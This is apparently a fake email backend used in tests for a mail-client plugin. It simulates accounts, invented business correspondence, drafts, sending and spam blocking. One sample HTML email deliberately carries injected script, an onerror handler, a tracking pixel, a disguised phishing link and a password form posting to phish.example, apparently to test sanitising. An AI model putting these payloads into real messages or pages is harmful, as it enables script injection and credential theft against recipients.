// 假后台：只在开发和测试时用，按 src/protocol.ts 的约定回答，不连网、不碰磁盘。人名、公司、地址都是编的。
// 测试可以直接改里面的东西（mails、drafts、next…），再调 changed()。
import { createHash, randomBytes } from 'node:crypto'
import { readFileSync } from 'node:fs'
import { rebound } from '../../src/worker/config.ts'
import { MailError } from '../../src/worker/fail.ts'
import { canAllow } from '../../src/worker/handoff/filter.ts'
import { createPending } from '../../src/worker/pending.ts'
import { accountAsks, accountChanges, describeChanges, settingAsks, settingChanges } from '../../src/worker/web/rules.ts'

export const VERSION = JSON.parse(readFileSync(new URL('../../orca-plugin.json', import.meta.url), 'utf8')).version
const MIN = 60_000, HOUR = 60 * MIN, DAY = 24 * HOUR
const id = (p) => `${p}_${randomBytes(4).toString('hex')}`
const door = (host, port, tls = 'direct') => ({ host, port, tls })
export const revOf = (d) => createHash('sha256').update(JSON.stringify([d.account, d.to, d.cc, d.bcc, d.subject, d.text, d.files, d.replyTo])).digest('hex').slice(0, 16)
/** 做不成时抛这个，外面变成 { fail }。 */
class Bad extends Error { constructor(kind, code, side = null) { super(`${kind} ${code ?? ''}`); this.fail = { kind, side, ...(code && { code }) } } }
export const bad = (kind, code, side) => new Bad(kind, code, side)
const pause = (ms) => new Promise((ok) => setTimeout(ok, ms))

const ME = { name: '林致远', addr: 'lin.zhiyuan@qinghe.example' }
const OTHER = { name: '林致远', addr: 'yourname@163.example' }
const SHEN = { name: '沈清禾', addr: 'shen.qinghe@yunhai.example' }
const account = (x) => ({ missing: 0, sender: '林致远', login: '', provider: 'aliyun', imap: door('imap.qinghe.example', 993), smtp: door('smtp.qinghe.example', 465), sentFolder: '', phase: 'idle', fail: null, lastAt: Date.now() - 2 * MIN, nextAt: Date.now() + 13 * MIN, push: true, passwordInMemoryOnly: false, sentMissing: false, ...x })
const DRAFT_TEXT = '清禾你好，\n\n新版报价单已核对，月单量满 3000 单享 92 折的阶梯方案我们这边可以确认。\n\n周四下午 3 点你有空吗？我们一起过一遍补充协议里的签收考核条款，没问题就走用印。\n\n致远'
export const DRAFT_NEW = DRAFT_TEXT.replace('周四下午 3 点你有空吗？我们一起', '周五上午 10 点你有空吗？我们拉法务陈思远一起')
const HTML = `<div style="font-family:sans-serif"><h2 style="color:#1a56db">华东仓 Q1 配送报价</h2><script>parent.document.title='坏了';document.body.innerHTML='坏了'</script><img src="https://track.yunhai.example/open.gif" width="1" height="1"><p>已更新杭州次日达阶梯价：</p><table border="1" cellpadding="8" style="border-collapse:collapse"><tr style="background:#eef3ff"><th>月单量</th><th>折扣</th></tr><tr><td>3000 单</td><td>92 折</td></tr><tr><td>5000 单</td><td>88 折</td></tr></table><p><img src="https://img.yunhai.example/banner.png" alt="线路图" width="420" height="120" onerror="document.title='坏了'"></p><p>详细条款见 <a href="https://yunhai.example/q1">报价说明</a>，对账请到 <a href="https://pay-yunhai.phish.example/login" onclick="alert(1)">https://yunhai.example/pay</a></p><form action="https://phish.example"><input name="password" placeholder="输入密码"><button>确认</button></form></div>`

export function createFake(scene = 'full') {
  const now = Date.now(), today = (h, m) => { const t = new Date(now).setHours(h, m, 0, 0); return t > now ? t - DAY : t }
  const listeners = new Set()
  const b = {
    /** 后台的版本；界面自己那份文件的版本，null 是读不到。 */
    version: VERSION, uiVersion: /** @type {string | null} */ (VERSION),
    picking: null, pickMs: 50, rev: now, calls: /** @type {{ name: string; input: any }[]} */ ([]),
    /** 下一次发信的结果：sent、failed、unsure、partly。sendMs 是发多久。 */
    outcome: 'sent', sendMs: 60,
    /** 某个请求下一次怎么做不成：{ 请求名: Bad }；always 里的每次都不成。 */
    next: {}, always: {}, /** 某个请求每次多等多久。 @type {Record<string, number>} */ slow: {},
    /** 能不能打开网页；打不开就回网址。 */
    web: (to) => { b.opened.push(to); return true }, opened: [],
    /** 面板看到哪；看过的草稿：编号 → 看过的样子。 */
    place: null, seen: new Map(), texts: new Map(), left: 0, errors: [],
    accounts: [account({ id: 'a_work', name: '工作邮箱', addr: ME.addr }), account({ id: 'a_home', name: '个人邮箱', addr: OTHER.addr, provider: 'netease', push: false, imap: door('imap.163.example', 993), smtp: door('smtp.163.example', 465) })],
    settings: { mode: 'silent', every: 15, bot: null, eventAccounts: [], filter: { junk: true, bounce: true, list: true, ads: true, system: true, notToMe: false, stranger: false, allow: ['@yunhai.example'], block: ['promo@flashdeal.example'] }, batch: { max: 5, waitMinutes: 2, perSenderHour: 5 }, confirmed: false },
    handoff: { waiting: 0, lastAt: null, problem: null }, eventCheck: null, hushing: false, broken: [],
    bots: [{ id: 'b_mail', name: '邮件助手', paused: false }, { id: 'b_kefu', name: '客服助手', paused: false }, { id: 'b_plan', name: '日程秘书', paused: true }], elsewhere: 1,
    mails: [], drafts: [], sent: [], transfers: [], trash: [], blocked: [], passwords: new Map([['a_work', true], ['a_home', true]]), files: new Map(),
    changed() { b.rev = Math.max(b.rev + 1, Date.now()); for (const f of listeners) f('changed', { rev: b.rev }) },
    post(name, data) { for (const f of listeners) f(name, data) },
    listen(f) { listeners.add(f); return () => listeners.delete(f) }
  }
  /** 和真后台用同一份；keep 可以改短来看过期。 */
  b.logs = []; const log = Object.fromEntries(['info', 'warn', 'error'].map((k) => [k, (ev, x) => b.logs.push({ ev, ...x })]))
  b.waitFor = (keep) => { b.pending = createPending({ log, keep, onChange: () => b.changed() }) }; b.waitFor(600_000)
  const mail = (who, x) => {
    const acc = x.account ?? 'a_work', me = acc === 'a_work' ? ME : OTHER, out = x.out === true
    const m = { id: id('m'), account: acc, conversation: `c_${acc}_${who.addr}`, out, from: out ? me : who, replyTo: null, to: out ? [who] : [me], cc: [], subject: '', at: now, unread: false, text: '', more: false, quoted: null, hidden: false, verified: 'yes', hasHtml: false, files: [], fail: null, ...x, who, kind: x.kind ?? 'person' }
    m.files = m.files.map((f, i) => ({ part: String(i + 2), ...f })); b.mails.push(m); return m
  }
  b.mail = mail
  b.draft = (x) => { const d = { id: id('d'), account: 'a_work', by: 'me', replyTo: null, to: [], cc: [], bcc: [], subject: '', text: '', files: [], at: Date.now(), send: null, touched: x.by === undefined, strangers: [], ...x }; b.drafts.unshift(d); return d }
  /** AI 又写了一遍：人没动过的才换得掉。 */
  b.aiRewrite = (d, x) => { if (d.touched || d.send) return false; Object.assign(d, x, { at: Date.now() }); b.changed(); return true }

  if (scene === 'empty') b.accounts = []
  else {
    const y = (h, m) => today(h, m) - (new Date(today(h, m)).toDateString() === new Date(now).toDateString() ? DAY : 0)
    mail(SHEN, { at: y(10, 15), subject: 'Q1 华东仓配送报价单确认', hasHtml: true, text: '致远你好，\n\n附件是 Q1 华东三仓（苏州、宁波、杭州）的新一季配送报价单与路线时效表。\n今年干线油费略有下调，苏州和宁波两仓首重价格比去年降了 0.3 元；杭州仓因为次日达覆盖增加，首重暂时持平。\n\n签收考核这一条，我们建议改成按月统计，低于 98.5% 的部分按单扣减。\n另外春节前后一周停收大件，请提前安排出货。\n\n有问题随时找我。\n沈清禾', quoted: '在 2026-12-27 16:40，林致远 写道：\n> 清禾，下周我们要定 Q1 物流预算，麻烦把华东三仓的新报价单整理发我一份。', files: [{ name: '华东仓Q1报价_v2.xlsx', size: 253952 }, { name: '路线时效表.pdf', size: 1258291 }] })
    mail(SHEN, { out: true, at: y(14, 20), subject: 'Re: Q1 华东仓配送报价单确认', text: '清禾你好，苏州和宁波两仓的价格我们这边核对没问题。\n杭州仓下季度预计单量会涨到每月 3000 单以上，能不能补充一个阶梯折扣？确认后我们就可以定协议。' })
    const m3 = mail(SHEN, { at: now - 90 * MIN, subject: 'Re: Q1 华东仓配送报价单确认', hasHtml: true, html: HTML, cc: [{ name: '周明远', addr: 'zhou.mingyuan@qinghe.example' }], text: '已更新杭州次日达阶梯价：月单量满 3000 单整体享 92 折，满 5000 单享 88 折。\n更新版报价单见附件，你看没问题的话，咱们约个时间对一下补充协议条款。', quoted: '在 2026-12-29 14:20，林致远 写道：\n> 杭州仓下季度预计单量会涨到每月 3000 单以上，能不能补充一个阶梯折扣？', files: [{ name: '华东仓Q1报价_v3.xlsx', size: 270336 }] })
    mail({ name: '周明远', addr: 'zhou.mingyuan@qinghe.example' }, { at: now - 25 * MIN, unread: true, subject: '12 月差旅报销单退回：缺一张住宿水单', text: '致远，\n\n你提交的杭州出差报销单（BX-1228）电子发票齐全，但还缺一张酒店住宿明细水单。\n麻烦在今天 17:00 前把水单照片直接回复这封邮件，补齐后可赶上本周五的批次打款。', files: [{ name: '差旅报销核对表.pdf', size: 190464 }] })
    const LUCAS = { name: 'Lucas Weber', addr: 'l.weber@nordicpack.example' }
    mail(LUCAS, { out: true, at: y(16, 10), subject: 'Packaging sample shipment & customs invoice', text: 'Hi Lucas,\n\nPlease confirm once the revised kraft carton samples are dispatched.' })
    mail(LUCAS, { at: now - 3 * HOUR, unread: true, subject: 'Re: Packaging sample shipment & customs invoice', text: 'Hi Zhiyuan,\n\nThe revised carton samples shipped via DHL this morning. Commercial invoice is attached for customs clearance.\nExpected arrival in Shanghai is Friday afternoon.', files: [{ name: 'CI-2026-8841.pdf', size: 421888 }] })
    mail({ name: '高婉宁', addr: 'gao.wanning@qinghe.example' }, { at: y(18, 12), subject: '下周二评审会议议程确认', text: '致远，\n\n下周二下午的季度评审会议议程已定稿，仓储看板改版放在第一项（14:00-14:40），会议室在 3 楼松柏厅。如需加材料提前发我。' })
    mail({ name: '优享办公商城', addr: 'promo@flashdeal.example' }, { account: 'a_home', kind: 'list', at: y(16, 40), subject: '【限时特惠】年终办公好物低至 3 折，领券立减 200', text: '尊敬的会员：年终办公好物大促火热开启，全场低至 3 折，企业采购满 1000 减 200！' })
    mail({ name: 'Hannah Brooks', addr: 'h.brooks@brightstudio.example' }, { at: now - 3 * DAY, subject: 'Updated brand color specs for Q1 catalog', text: 'Hi Zhiyuan,\n\nAttached is the final CMYK and Pantone breakdown for the Q1 print catalog.', files: [{ name: 'brand-colors-q1.pdf', size: 880640 }] })
    b.shen = m3
    b.aiDraft = b.draft({ by: { bot: '邮件助手' }, replyTo: m3.id, to: [SHEN.addr], cc: ['zhou.mingyuan@qinghe.example'], subject: 'Re: Q1 华东仓配送报价单确认', text: DRAFT_TEXT, at: now - 40 * MIN })
    b.blocked = [
      ['ads', { name: '优享办公商城', addr: 'promo@flashdeal.example' }, '【限时特惠】年终办公好物低至 3 折，领券立减 200', '带退订标记的群发邮件', 'a_home'],
      ['list', { name: 'Weekly SaaS Digest', addr: 'digest@saasweekly.example' }, 'Weekly SaaS Digest #148: Top automation tools', '订阅列表发来的', 'a_work'],
      ['system', { name: '考勤系统', addr: 'noreply@attendance.example' }, '【系统自动通知】12 月考勤汇总已生成', '不用回复的系统地址', 'a_work'],
      ['code', { name: '云端账号', addr: 'verify@cloudid.example' }, '你的登录验证码', '验证码', 'a_work'],
      ['bounce', { name: 'Mail Delivery System', addr: 'mailer-daemon@qinghe.example' }, 'Undelivered Mail Returned to Sender', '退信', 'a_work']
    ].map(([why, from, subject, detail, acc], i) => { const m = mail(from, { account: acc, kind: 'list', subject, at: now - (i + 1) * 47 * MIN, text: `${subject}\n\n这是一封不用人处理的信。`, hide: true }); return { mail: m.id, from, subject, at: m.at, account: acc, why, detail, always: canAllow({ why, detail }) } })
  }

  const acc = (i) => b.accounts.find((a) => a.id === i) ?? (() => { throw bad('not-found', 'ACCOUNT') })()
  const mailOf = (i) => b.mails.find((m) => m.id === i) ?? (() => { throw bad('not-found', 'MAIL') })()
  const draftOf = (i) => b.drafts.find((d) => d.id === i) ?? (() => { throw bad('not-found', 'DRAFT') })()
  const showMail = ({ who, kind, html, hide, full, ...m }) => m
  const showDraft = ({ touched, ...d }) => ({ ...d, files: d.files.map(({ id, name, size }) => ({ id, name, size })), rev: revOf(d) })
  b.show = showDraft
  const state = () => {
    const drafts = b.drafts.filter((d) => !d.send)
    return { rev: b.rev, version: b.version, accounts: b.accounts.map((a) => ({ ...a, unread: b.mails.filter((m) => m.account === a.id && m.unread && !m.out && !m.hide).length })), settings: b.settings, handoff: b.handoff, eventCheck: b.eventCheck, hushing: b.hushing, drafts: drafts.length, aiDrafts: drafts.filter((d) => d.by !== 'me').length, outbox: b.drafts.length - drafts.length, blocked: b.blocked.length, blockedCodes: b.blocked.filter((x) => x.why === 'code').length, pending: b.pending.list(), trashed: b.trash.length, broken: b.broken }
  }
  b.state = state
  const page = (all, after, size) => { const at = after ? Number(after) : 0; return { items: all.slice(at, at + size), next: at + size < all.length ? String(at + size) : null } }
  const conversations = (i, some = b.mails) => {
    const groups = Map.groupBy(some.filter((m) => !m.hide), (m) => m.conversation), words = (i.q ?? '').toLowerCase().split(/\s+/).filter(Boolean)
    return [...groups.values()].flatMap((all) => {
      const ms = all.toSorted((x, y) => x.at - y.at), shown = ms.filter((m) => m.out === (i.box === 'sent')), m = shown.at(-1); if (!m) return []
      const ai = b.drafts.find((d) => !d.send && d.by !== 'me' && ms.some((x) => x.id === d.replyTo))
      const ok = (!i.account || m.account === i.account) && (!i.unread || shown.some((x) => x.unread)) && (!i.hasFile || ms.some((x) => x.files.length > 0)) && (!i.aiDraft || ai) && (!i.since || m.at >= i.since) && (!i.from || `${m.who.name} ${m.who.addr}`.toLowerCase().includes(i.from.toLowerCase())) && words.every((w) => ms.some((x) => `${x.who.name} ${x.who.addr} ${x.subject} ${x.text}`.toLowerCase().includes(w)))
      return ok ? [{ id: m.conversation, account: m.account, who: m.who, kind: m.kind, count: ms.length, unread: ms.filter((x) => x.unread && !x.out).length, at: m.at, subject: m.subject, snippet: m.text.replace(/\s+/g, ' ').slice(0, 120), hasFile: ms.some((x) => x.files.length > 0), aiDraft: ai?.id ?? null }] : []
    }).sort((x, y) => y.at - x.at)
  }
  /** 改动记得通知；回答由 run 统一变成 JSON，免得测试改到同一个东西。 */
  const calls = {
    state,
    'account.guess': ({ addr }) => {
      const domain = addr.split('@')[1]?.toLowerCase() ?? ''; if (!domain.includes('.')) throw bad('bad-input', 'ADDR')
      if (/^(outlook|hotmail|live)\.|exchange/.test(domain)) return { ok: false, label: 'Outlook', why: '微软的邮箱不能用密码登录' }
      if (domain.startsWith('163.')) return { ok: true, provider: 'netease', label: '网易邮箱', imap: door('imap.163.com', 993), smtp: door('smtp.163.com', 465), help: '不是登录密码。在邮箱网页版「设置 → POP3/SMTP/IMAP」里打开 IMAP/SMTP，新增一个授权码', note: '这个邮箱不能即时通知，会改成每 2 分钟看一次' }
      if (domain.startsWith('qq.')) return { ok: true, provider: 'qq', label: 'QQ 邮箱', imap: door('imap.qq.com', 993), smtp: door('smtp.qq.com', 465), help: '不是 QQ 密码。在 QQ 邮箱网页版「设置 → 账号」里打开 IMAP/SMTP，生成 16 位授权码', note: null }
      if (domain === 'qinghe.example') return { ok: true, provider: 'aliyun', label: '阿里企业邮箱', imap: door('imap.qiye.aliyun.com', 993), smtp: door('smtp.qiye.aliyun.com', 465), help: '填邮箱的登录密码。开了「三方客户端安全密码」的，填那个密码', note: null }
      return { ok: true, provider: 'other', label: '其他邮箱', imap: door(`imap.${domain}`, 993), smtp: door(`smtp.${domain}`, 465), help: '填邮箱的密码。有的邮箱要用单独的授权码，看邮箱网页版的设置', note: null }
    },
    'account.test': (i) => { check(i); return b.test ?? { imap: 'ok', smtp: 'ok', push: !/163/.test(i.imap.host) } },
    'pending.answer': async ({ id: i, yes }) => { await b.pending.answer(i, yes); return state() },
    'account.save': (i, by) => {
      check(i); const t = b.test; if (t && t.imap !== 'ok') return { fail: t.imap }; if (t && t.smtp !== 'ok') return { fail: t.smtp }
      const { password, id: old, ...x } = i, put = () => { const a = old ? acc(old) : account({ id: id('a'), push: !/163/.test(i.imap.host) }); Object.assign(a, x, { phase: 'idle', fail: null }); if (!old) b.accounts.push(a); b.passwords.set(a.id, true); b.changed() }
      const was = old ? acc(old) : null, only = (a) => ({ name: a.name, addr: a.addr, sender: a.sender ?? '', login: a.login ?? '', sentFolder: a.sentFolder ?? '', provider: a.provider, imap: a.imap, smtp: a.smtp }), diff = was ? accountChanges(only(was), only(i)) : []
      if (!was) b.pending.ask({ kind: 'add', account: null, name: i.name, addr: i.addr, login: i.login ?? '', imap: i.imap, smtp: i.smtp }, by, async () => put()); else if (accountAsks(diff).length > 0) b.pending.ask({ kind: 'change', account: was.id, name: was.name, addr: was.addr, changes: describeChanges(only(was), only(i), diff) }, by, async () => put()); else put()
      return state()
    },
    'account.remove': ({ id: i }, by) => { b.pending.ask({ kind: 'remove', account: i, name: acc(i).name, addr: acc(i).addr }, by, async () => { b.accounts = b.accounts.filter((a) => a.id !== i); b.mails = b.mails.filter((m) => m.account !== i); b.drafts = b.drafts.filter((d) => d.account !== i); b.settings.eventAccounts = b.settings.eventAccounts.filter((x) => x !== i); b.changed() }); return state() },
    'account.folders': ({ id: i }) => { acc(i); return { folders: [{ path: 'INBOX', use: 'inbox' }, { path: '已发送邮件', use: null }, { path: '草稿箱', use: 'drafts' }, { path: '已删除', use: 'trash' }] } },
    'settings.save': (i, by) => {
      const { confirmed: _, ...rest } = i, next = { ...b.settings, ...rest }; if (next.mode === 'event' && !next.bot) throw bad('no-bot', 'NO_BOT'); const asks = settingAsks(settingChanges(b.settings, { ...next, filter: { ...b.settings.filter, ...i.filter }, batch: { ...b.settings.batch, ...i.batch } })); let was = b.settings.mode === 'event' ? { bot: b.settings.bot, accounts: b.settings.eventAccounts } : null
      if (was && asks.length > 0) { const kept = was.accounts.filter((x) => next.eventAccounts.includes(x)); b.settings = { ...b.settings, eventAccounts: kept, ...(kept.length === 0 && { mode: 'silent' }) }; was = kept.length > 0 ? { ...was, accounts: kept } : null }
      if (asks.length > 0 && !(b.settings.confirmed && asks.every((k) => k === 'mode.event'))) { b.pending.ask({ kind: 'event', account: null, name: '', addr: '', bot: next.bot, accounts: next.eventAccounts.map((x) => ({ id: x, addr: acc(x).addr })), was }, by, async () => { b.settings = { ...next, confirmed: true }; b.changed() }); return state() }
      if (i.mode === 'silent') b.eventCheck = null; if (next.mode === 'event' && next.eventAccounts.length === 0) next.mode = 'silent'
      if (i.eventAccounts || i.mode) b.pending.drop((x) => x.kind === 'event', '收信方式又改过了')
      b.settings = { ...next, filter: { ...b.settings.filter, ...i.filter }, batch: { ...b.settings.batch, ...i.batch } }; b.changed(); return state()
    },
    bots: () => ({ bots: b.bots, elsewhere: b.elsewhere }),
    check: async ({ account: i }) => { const some = i ? [acc(i)] : b.accounts; some.forEach((a) => { a.phase = 'checking' }); b.changed(); void pause(b.checkMs ?? 300).then(() => { some.forEach((a) => { a.phase = a.fail ? 'failed' : 'idle'; if (!a.fail) a.lastAt = Date.now() }); b.changed() }); return { started: true } },
    conversations: (i) => page(conversations(i), i.after, 50),
    conversation: ({ id: i, before }) => {
      const all = b.mails.filter((m) => m.conversation === i && !m.hide).toSorted((x, y) => x.at - y.at); if (all.length === 0) throw bad('not-found', 'CONVERSATION')
      const end = before ? Number(before) : all.length, from = Math.max(0, end - 20); return { count: all.length, items: all.slice(from, end).map(showMail), next: from > 0 ? String(from) : null }
    },
    'mail.full': ({ id: i }) => { const m = mailOf(i); if (m.full) { m.text = m.full; m.more = false } return showMail(m) },
    'mail.html': ({ id: i }) => { const m = mailOf(i); if (!m.html) throw bad('not-found', 'HTML'); return { html: m.html, images: m.images ?? {}, cut: m.cut === true } },
    'mail.seen': ({ ids, seen }) => { let done = 0; for (const m of b.mails) if (ids.includes(m.id) && m.unread === seen) { m.unread = !seen; done++ } if (done) b.changed(); return { done } },
    'mail.trash': async ({ ids, conversation, count }) => {
      const some = b.mails.filter((m) => (conversation ? m.conversation === conversation && !m.hide : ids.includes(m.id))); if (some.length === 0) throw bad('not-found', 'MAIL'); if (count !== undefined && count !== some.length) throw bad('bad-input', 'GROUP_CHANGED'); await pause(b.trashMs ?? 40)
      const go = b.trashOnly ? some.slice(0, b.trashOnly) : some; b.mails = b.mails.filter((m) => !go.includes(m)); b.trash.unshift(...go.map((m, i) => ({ m, trashedAt: Date.now() - i }))); b.changed(); return { done: go.length, ids: go.map((m) => m.id), rest: go.length < some.length && !b.trashQuiet ? { kind: 'timeout', side: 'imap', code: 'ETIMEDOUT' } : null }
    },
    'mail.restore': async ({ ids }) => {
      const some = b.trash.filter((t) => ids.includes(t.m.id)); if (some.length === 0) throw bad('not-found', 'TRASH_GONE'); await pause(40)
      b.trash = b.trash.filter((t) => !some.includes(t)); b.mails.push(...some.map(({ m }) => ({ ...m, id: id('m') }))); b.changed(); return { done: some.length }
    },
    trash: ({ account: i, after } = {}) => page(b.trash.filter((t) => !i || t.m.account === i).map(({ m, trashedAt }) => ({ id: m.id, account: m.account, box: m.out ? 'sent' : 'inbox', from: m.from, to: m.to, subject: m.subject, snippet: m.text.replace(/\s+/g, ' ').slice(0, 120), at: m.at, trashedAt })), after, 50),
    'search.server': async ({ account: i, q }) => { acc(i); await pause(80); for (const m of b.mails) if (m.account === i && m.old && `${m.who.name} ${m.subject}`.includes(q)) m.hide = false; return { items: conversations({ box: 'inbox', account: i, q }).slice(0, 50) } },
    'file.save': ({ mail: i, part }) => {
      const m = mailOf(i), f = m.files.find((x) => x.part === part); if (!f) throw bad('not-found', 'PART')
      const t = { id: id('t'), mail: i, part, name: f.name, size: f.size, got: 0, status: 'running', path: null, fail: null, short: b.short ?? 0, at: Date.now() }; b.transfers.push(t)
      if (b.holdAt !== undefined) { t.got = Math.round(f.size * b.holdAt); return { id: t.id } }
      const step = () => { if (t.status !== 'running') return; t.got = Math.min(t.size, t.got + Math.ceil(t.size / 4)); if (t.got >= t.size) { t.status = 'done'; t.path = `/下载/${t.name}` } else setTimeout(step, 60); b.changed() }; setTimeout(step, 30); return { id: t.id }
    },
    'file.open': ({ id: i }) => { if (!b.transfers.some((t) => t.id === i && t.path)) throw bad('not-found', 'FILE'); return { opened: true } },
    'file.cancel': ({ id: i }) => { const t = b.transfers.find((x) => x.id === i); if (t?.status !== 'running') return { ok: false }; t.status = 'cancelled'; b.changed(); return { ok: true } },
    transfers: () => ({ items: b.transfers }),
    drafts: () => ({ items: b.drafts.toSorted((x, y) => y.at - x.at).map(showDraft), left: b.left, sent: b.sent, picking: b.picking }),
    'draft.text': ({ upload, seq, text }) => { const had = seq === 0 ? [] : b.texts.get(upload); if (had?.length !== seq) throw bad('bad-input', 'UPLOAD'); had.push(text); b.texts.set(upload, had); if (Buffer.byteLength(had.join('')) > 512 * 1024) throw bad('too-big', 'TEXT'); return { got: had.length } },
    'draft.seen': ({ id: i, rev }) => { const d = draftOf(i); if (revOf(d) !== rev) return { ok: false }; b.seen.set(i, showDraft(d)); return { ok: true } },
    'panel.load': () => ({ place: b.place, seen: [...b.seen].flatMap(([i, was]) => { const d = b.drafts.find((x) => x.id === i); return d ? [{ id: i, was: revOf(d) === was.rev ? null : was }] : [] }) }),
    'panel.place': (p) => { b.place = p; return { ok: true } },
    'ui.version': () => ({ ok: true }),
    'ui.error': (e) => { b.errors.push(e); return { ok: true } },
    'blocked.peek': ({ mail: i }) => { if (!b.blocked.some((x) => x.mail === i)) throw bad('not-found', 'MAIL'); return showMail(mailOf(i)) },
    'draft.start': (i) => {
      const m = i.mail ? mailOf(i.mail) : null, a = m?.account ?? i.account ?? b.accounts[0].id, me = acc(a).addr, first = m ? (m.out ? m.to : [m.replyTo ?? m.from]) : []
      const re = i.kind === 'reply' || i.kind === 'reply-all'
      const d = b.draft({ account: a, touched: false, replyTo: re ? m.id : null, to: re ? [...new Set([...first, ...(i.kind === 'reply-all' && !m.out ? m.to : [])].map((p) => p.addr))].filter((x) => x !== me) : [], cc: i.kind === 'reply-all' ? m.cc.map((p) => p.addr).filter((x) => x !== me) : [], subject: m ? `${re ? 'Re' : 'Fwd'}: ${m.subject.replace(/^(re|fwd): */i, '')}` : '', text: i.kind === 'forward' ? `\n\n---------- 转发的邮件 ----------\n发件人：${m.from.name}\n\n${m.text}` : '', files: i.kind === 'forward' ? m.files.map((f) => ({ id: id('f'), name: f.name, size: f.size })) : [] })
      b.changed(); return showDraft(d)
    },
    'draft.save': (i) => {
      acc(i.account); const d = i.id ? draftOf(i.id) : b.draft({}); if (d.send?.phase === 'sending') throw bad('bad-input', 'SENDING')
      Object.assign(d, { account: i.account, to: i.to, cc: i.cc, bcc: i.bcc, subject: i.subject, text: i.textFrom ? b.texts.get(i.textFrom).join('') : i.text, touched: true, at: Date.now() }, i.files && { files: d.files.filter((f) => i.files.includes(f.id)) }); if (d.by !== 'me') b.seen.set(d.id, showDraft(d)); b.changed(); return showDraft(d)
    },
    'draft.drop': ({ id: i }) => { const had = b.drafts.length; b.drafts = b.drafts.filter((d) => d.id !== i); if (had !== b.drafts.length) b.changed(); return { ok: had !== b.drafts.length } },
    'draft.pick': ({ id: i, stop }) => { if (stop) { b.picking = null; b.changed(); return { opened: false } } const d = draftOf(i); b.picking = i; b.changed(); setTimeout(() => { if (b.picking !== i) return; b.picking = null; if (b.pickFail) { b.post('pick.failed', { draft: i, fail: b.pickFail }); b.changed(); return } d.files.push({ id: id('f'), name: '补充协议_草案.docx', size: 88064 }); d.touched = true; b.changed() }, b.pickMs); return { opened: true } },
    'draft.file': (i) => { const d = draftOf(i.id), had = b.files.get(i.upload) ?? 0, got = had + Buffer.from(i.data, 'base64').length; b.files.set(i.upload, got); if (i.last) { d.files.push({ id: id('f'), name: i.name, size: got }); d.touched = true; b.changed() } return { got } },
    send: ({ draft, rev, again }) => {
      if (b.sent.some((s) => s.draft === draft)) return { phase: 'sent' }
      const d = draftOf(draft); if (d.send?.phase === 'sending') return { phase: 'sending' }
      if (b.picking === draft) throw bad('bad-input', 'PICKING'); if (!rev) throw bad('bad-input', 'NO_REV')
      if (revOf(d) !== rev) throw bad('bad-input', 'CHANGED')
      const all = [...d.to, ...d.cc, ...d.bcc]; if (all.length === 0) throw bad('bad-input', 'NO_TO'); if (!all.every((x) => /^\S+@\S+\.\S+$/.test(x))) throw bad('bad-input', 'TO')
      if (d.send?.phase === 'unsure' && !again) throw bad('bad-input', 'DOUBT')
      d.send = { phase: 'sending', fail: null, rejected: [] }; b.delivered = (b.delivered ?? 0) + 1; b.changed()
      setTimeout(() => {
        if (b.outcome === 'sent') { b.drafts = b.drafts.filter((x) => x !== d); b.sent.unshift({ draft: d.id, account: d.account, at: Date.now(), to: d.to, subject: d.subject, rejected: [], copy: 'saved' }); const w = b.mails.find((m) => m.who.addr === d.to[0])?.who ?? { name: '', addr: d.to[0] }; mail(w, { account: d.account, out: true, subject: d.subject, text: d.text, at: Date.now() }) }
        else if (b.outcome !== 'sending') d.send = b.outcome === 'failed' ? { phase: 'failed', fail: { kind: 'timeout', side: 'smtp', code: 'ETIMEDOUT' }, rejected: [] } : b.outcome === 'unsure' ? { phase: 'unsure', fail: { kind: 'network', side: 'smtp' }, rejected: [] } : { phase: 'partly', fail: { kind: 'rejected', side: 'smtp', code: 'PARTLY' }, rejected: [all.at(-1)] }
        b.changed()
      }, b.sendMs)
      return { phase: 'sending' }
    },
    blocked: ({ why, after } = {}) => { const counts = {}; for (const x of b.blocked) counts[x.why] = (counts[x.why] ?? 0) + 1; return { ...page(b.blocked.filter((x) => !why || [why].flat().includes(x.why)), after, 50), counts } },
    'blocked.pass': ({ mail: i, always }) => { const x = b.blocked.find((y) => y.mail === i); if (!x) throw bad('not-found', 'MAIL'); if (!b.settings.bot) throw bad('no-bot', 'NO_BOT'); b.blocked = b.blocked.filter((y) => y !== x); if (always) b.settings.filter = { ...b.settings.filter, allow: [...b.settings.filter.allow, x.from.addr] }; b.changed(); return { ok: true } },
    'web.open': (i) => { const opened = b.web(i); return { opened, url: opened ? null : 'http://127.0.0.1:1/x/#key=假的' } },
    wipe: ({ confirm }, by) => { if (confirm !== true) throw bad('bad-input', 'CONFIRM'); b.pending.ask({ kind: 'wipe', account: null, name: '', addr: '' }, by, async () => { b.accounts = []; b.mails = []; b.drafts = []; b.sent = []; b.trash = []; b.blocked = []; b.settings = { ...b.settings, mode: 'silent', bot: null, eventAccounts: [], confirmed: false }; b.changed() }); return state() }
  }
  function check(i) {
    if (!/^\S+@\S+\.\S+$/.test(i.addr)) throw bad('bad-input', 'ADDR')
    if (!i.id && b.accounts.some((a) => a.addr === i.addr)) throw bad('bad-input', 'TAKEN')
    const old = i.id ? acc(i.id) : null; if (!i.password && old && rebound({ ...old, login: old.login ?? '' }, { ...i, login: i.login ?? '' })) throw bad('no-password', 'HOST_CHANGED'); if (!i.password && !old) throw bad('no-password', 'NO_PASSWORD')
  }
  /** by 是哪个网页，和真后台一样：网页只看得到自己提的；空着是面板。密码不留在记录里，只记有没有。 @returns {Promise<any>} */
  b.run = async (name, input = {}, by = null) => {
    b.calls.push({ name, at: Date.now(), input: input && 'password' in input ? { ...input, password: input.password ? '（有）' : '' } : input })
    try {
      if (b.slow[name]) await pause(b.slow[name])
      const no = b.always[name] ?? b.next[name]; delete b.next[name]; if (no) throw no
      if (!calls[name]) throw bad('not-yet', 'NO_CALL')
      const r = await calls[name](input ?? {}, by); return structuredClone(by && r && 'pending' in r && 'rev' in r ? { ...r, ...b.pending.listFor(by) } : r)
    } catch (e) { if (e instanceof Bad || e instanceof MailError) return { fail: e instanceof MailError ? { kind: e.kind, side: null, code: e.code } : e.fail }; console.error(`假后台 ${name} 出错`, e); return { fail: { kind: 'unknown', side: null } } }
  }
  if (scene === 'many') for (let i = 0; i < 3000; i++) mail({ name: `客户 ${String(i).padStart(4, '0')}`, addr: `kehu${i}@many.example` }, { at: now - DAY - i * 7 * MIN, subject: `第 ${i} 号询价`, text: `第 ${i} 封的正文` })
  return b
}
